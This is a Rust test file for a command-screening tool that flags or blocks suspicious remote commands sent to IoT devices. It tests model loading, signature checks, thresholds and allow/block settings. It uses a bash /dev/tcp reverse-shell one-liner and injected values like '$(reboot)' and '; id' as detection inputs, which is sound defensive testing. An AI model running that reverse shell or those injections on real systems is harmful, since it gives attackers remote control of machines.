//! Runs the check as the mapper does: the operation is on stdin, and the exit status is the answer

use serde_json::json;
use serde_json::Value;
use std::io::BufRead;
use std::io::BufReader;
use std::io::Write;
use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;
use std::process::Child;
use std::process::Command;
use std::process::Output;
use std::process::Stdio;
use std::sync::atomic::AtomicU32;
use std::sync::atomic::Ordering;

const REVERSE_SHELL: &str = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";

#[test]
fn reports_a_suspicious_command_with_the_built_in_model() {
    let t = Setup::new();
    let output = t.check(&command(REVERSE_SHELL));
    assert!(output.status.success());
    assert!(stderr(&output).contains("suspicious_command"));
    assert_eq!(stderr(&t.check(&command("uptime"))), "");
}

#[test]
fn accepts_the_other_operations() {
    let t = Setup::new();
    t.configure(json!({"block": "suspicious"}));
    let restart = operation("c8y_Restart", json!({"text": REVERSE_SHELL}));
    assert!(t.check(&restart).status.success());
}

#[test]
fn never_reports_an_allowed_command() {
    let t = Setup::new();
    t.configure(json!({"allow": [REVERSE_SHELL]}));
    assert_eq!(stderr(&t.check(&command(REVERSE_SHELL))), "");
    let other = format!("{REVERSE_SHELL} ; id");
    assert!(stderr(&t.check(&command(&other))).contains("suspicious_command"));
}

#[test]
fn uses_the_model_of_the_device() {
    let t = Setup::new();
    assert_ne!(t.model_version(), "test-2");
    t.write("model.bin", &model("test-2", 0.0));
    assert_eq!(t.model_version(), "test-2");
    // Everything is suspicious for this model
    let output = t.check(&command("uptime"));
    assert!(stderr(&output).contains(r#""model":"test-2""#));
}

#[test]
fn falls_back_to_the_built_in_model_when_an_update_is_broken() {
    let t = Setup::new();
    t.configure(json!({"block": "suspicious"}));
    t.write("model.bin", &model("test-2", 0.0)[..1000]);
    let output = t.check(&command("uptime"));
    assert!(output.status.success());
    assert!(stderr(&output).contains("model_not_used"));
    assert!(!t.check(&command(REVERSE_SHELL)).status.success());
}

#[test]
fn uses_a_signed_model_when_signatures_are_not_required() {
    let t = Setup::new();
    t.write("model.bin", &signed(model("test-2", 0.0)));
    assert_eq!(t.model_version(), "test-2");
}

#[test]
fn only_uses_a_model_accepted_by_tedge_when_signatures_are_required() {
    let t = Setup::new();
    let signed = signed(model("test-2", 0.0));
    t.write("expected", &signed);
    let tedge = t.program(
        "tedge",
        "[ \"$*\" = 'verify --purpose suspicious-command-model --attached -' ] || exit 2
        cmp -s - \"$(dirname \"$0\")/expected\" && exit
        printf 'Error: failed\\n\\nCaused by:\\n    The file is not signed\\n' >&2
        exit 1",
    );
    t.configure(json!({"require_signed_model": true, "tedge": tedge}));

    t.write("model.bin", &signed);
    assert_eq!(t.model_version(), "test-2");

    t.write("model.bin", &model("test-2", 0.0));
    let output = t.check(&command(REVERSE_SHELL));
    let alerts = stderr(&output);
    assert!(
        alerts.contains("model.bin': The file is not signed"),
        "{alerts}"
    );
    assert!(alerts.contains("suspicious_command"), "{alerts}");
    assert!(!alerts.contains(r#""model":"test-2""#), "{alerts}");
}

#[test]
fn does_not_use_an_unverified_model_when_tedge_is_missing() {
    let t = Setup::new();
    t.configure(json!({"require_signed_model": true, "tedge": "/missing/tedge"}));
    t.write("model.bin", &signed(model("test-2", 0.0)));
    let output = t.check(&command("uptime"));
    assert!(output.status.success());
    assert!(stderr(&output).contains("Failed to run '/missing/tedge'"));
}

#[test]
fn ignores_the_thresholds_tuned_for_another_model() {
    let t = Setup::new();
    t.write("model.bin", &model("test-2", 0.0));
    let tuned = |version: &str| {
        json!({
            "model": version,
            "suspicious": 1.0, "high": 1.0, "suspicious_long": 1.0, "high_long": 1.0,
        })
    };
    t.write("thresholds.json", tuned("test-2").to_string().as_bytes());
    assert_eq!(stderr(&t.check(&command("uptime"))), "");
    t.write("thresholds.json", tuned("test-1").to_string().as_bytes());
    assert!(stderr(&t.check(&command("uptime"))).contains("suspicious_command"));
}

#[test]
fn tune_only_changes_the_thresholds_of_the_kind_of_command_it_was_given() {
    let t = Setup::new();
    let mut child = t.start(&["tune", "--fpr", "0.1"]);
    let mut stdin = child.stdin.take().unwrap();
    for name in ["ls", "id", "ps", "df", "du", "ip", "wc", "tr", "nl", "od"] {
        writeln!(stdin, "{name}").unwrap();
    }
    drop(stdin);
    let output = child.wait_with_output().unwrap();
    assert!(output.status.success(), "{}", stderr(&output));
    let tuned: Value = serde_json::from_slice(&output.stdout).unwrap();
    let model = t.model();
    assert_eq!(tuned["suspicious"], json!(0.2));
    assert_eq!(tuned["suspicious_long"], model["suspicious_long"]);
    assert_eq!(tuned["model"], model["model"]);
}

#[test]
fn watch_uses_a_new_model_without_a_restart() {
    let t = Setup::new();
    let mut child = t.start(&["watch", "--all"]);
    let mut stdin = child.stdin.take().unwrap();
    let mut alerts = BufReader::new(child.stderr.take().unwrap()).lines();
    let mut run = |pid: u32, text: &str| {
        let event = json!({"pid": pid, "ppid": 1, "exe": "/bin/sh", "argv": ["sh", "-c", text]});
        writeln!(stdin, "{event}").unwrap();
    };
    run(900_001, REVERSE_SHELL);
    assert!(!alerts.next().unwrap().unwrap().contains("test-2"));
    t.write("model.bin", &model("test-2", 0.0));
    run(900_002, "uptime");
    assert!(alerts.next().unwrap().unwrap().contains("test-2"));
    drop(stdin);
    assert!(child.wait().unwrap().success());
}

#[test]
fn refuses_a_suspicious_command_only_when_configured_to() {
    let t = Setup::new();
    assert!(t.check(&command(REVERSE_SHELL)).status.success());
    t.configure(json!({"block": "high"}));
    let output = t.check(&command(REVERSE_SHELL));
    assert!(refusal(&output).starts_with("Suspicious command: "));
    assert!(t.check(&command("uptime")).status.success());
}

#[test]
fn refuses_a_command_it_cannot_read_when_configured_to_block() {
    let t = Setup::new();
    let smartrest = json!({
        "version": 1,
        "device": "dev01",
        "name": "c8y_Command",
        "smartrest": format!("511,dev01,{REVERSE_SHELL}"),
    });
    let unreadable = [
        operation("c8y_Command", json!({"text": ["$(reboot)"]})),
        operation("c8y_Command", json!("reboot")),
        smartrest,
    ];
    for operation in &unreadable {
        let output = t.check(operation);
        assert!(output.status.success(), "{operation}");
        assert!(stderr(&output).contains("cannot be read"), "{operation}");
    }
    t.configure(json!({"block": "high"}));
    for operation in &unreadable {
        let output = t.check(operation);
        assert!(refusal(&output).contains("cannot be read"), "{operation}");
    }
    let restart = operation("c8y_Restart", json!({}));
    assert!(t.check(&restart).status.success());
}

fn command(text: &str) -> Value {
    operation("c8y_Command", json!({"text": text}))
}

fn operation(name: &str, fragment: Value) -> Value {
    json!({
        "version": 1,
        "device": "dev01",
        "name": name,
        "operation": {"id": "1", name: fragment},
    })
}

fn stderr(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

/// The reason of a refusal, as read by the mapper
fn refusal(output: &Output) -> String {
    assert!(!output.status.success(), "not refused");
    stderr(output).lines().last().unwrap_or_default().to_owned()
}

/// The built-in model with another version, reporting any command from this score
fn model(version: &str, suspicious: f64) -> Vec<u8> {
    let path = concat!(env!("CARGO_MANIFEST_DIR"), "/../model/model.bin");
    let bytes = std::fs::read(path).unwrap();
    let len = u32::from_le_bytes(bytes[4..8].try_into().unwrap()) as usize;
    let mut header: Value = serde_json::from_slice(&bytes[8..8 + len]).unwrap();
    header["version"] = json!(version);
    header["thresholds"]["suspicious"] = json!(suspicious);
    header["thresholds"]["high"] = json!(1.0);
    let header = header.to_string();
    let len = u32::try_from(header.len()).unwrap().to_le_bytes();
    [
        &bytes[..4],
        &len,
        header.as_bytes(),
        &bytes[bytes.len() - 65536..],
    ]
    .concat()
}

/// The configuration of a device, which is the default one until a file is written
/// Adds the text of a signature, whose value is not checked here
fn signed(mut model: Vec<u8>) -> Vec<u8> {
    model.extend(b"-----BEGIN SSH SIGNATURE-----\nU1NIU0lH\n-----END SSH SIGNATURE-----\n");
    model
}

struct Setup {
    dir: PathBuf,
}

impl Setup {
    fn new() -> Self {
        static COUNT: AtomicU32 = AtomicU32::new(0);
        let id = COUNT.fetch_add(1, Ordering::Relaxed);
        let name = format!("suspicious-command-check-{}-{id}", std::process::id());
        let dir = std::env::temp_dir().join(name);
        std::fs::create_dir_all(&dir).unwrap();
        Setup { dir }
    }

    /// Writes a file at once, as an update of the configuration does
    fn write(&self, name: &str, content: &[u8]) {
        let new = self.dir.join("new");
        std::fs::write(&new, content).unwrap();
        std::fs::rename(new, self.dir.join(name)).unwrap();
    }

    fn program(&self, name: &str, script: &str) -> PathBuf {
        let path = self.dir.join(name);
        std::fs::write(&path, format!("#!/bin/sh\n{script}\n")).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        path
    }

    fn model(&self) -> Value {
        let output = self.start(&["model"]).wait_with_output().unwrap();
        serde_json::from_slice(&output.stdout).unwrap()
    }

    fn model_version(&self) -> String {
        self.model()["model"].as_str().unwrap().to_owned()
    }

    fn configure(&self, config: Value) {
        self.write("config.json", config.to_string().as_bytes());
    }

    fn start(&self, args: &[&str]) -> Child {
        Command::new(env!("CARGO_BIN_EXE_suspicious-command"))
            .arg("--config")
            .arg(&self.dir)
            .args(args)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap()
    }

    fn check(&self, operation: &Value) -> Output {
        let mut child = self.start(&[]);
        let mut stdin = child.stdin.take().unwrap();
        stdin.write_all(operation.to_string().as_bytes()).unwrap();
        drop(stdin);
        child.wait_with_output().unwrap()
    }
}

impl Drop for Setup {
    fn drop(&mut self) {
        std::fs::remove_dir_all(&self.dir).unwrap();
    }
}
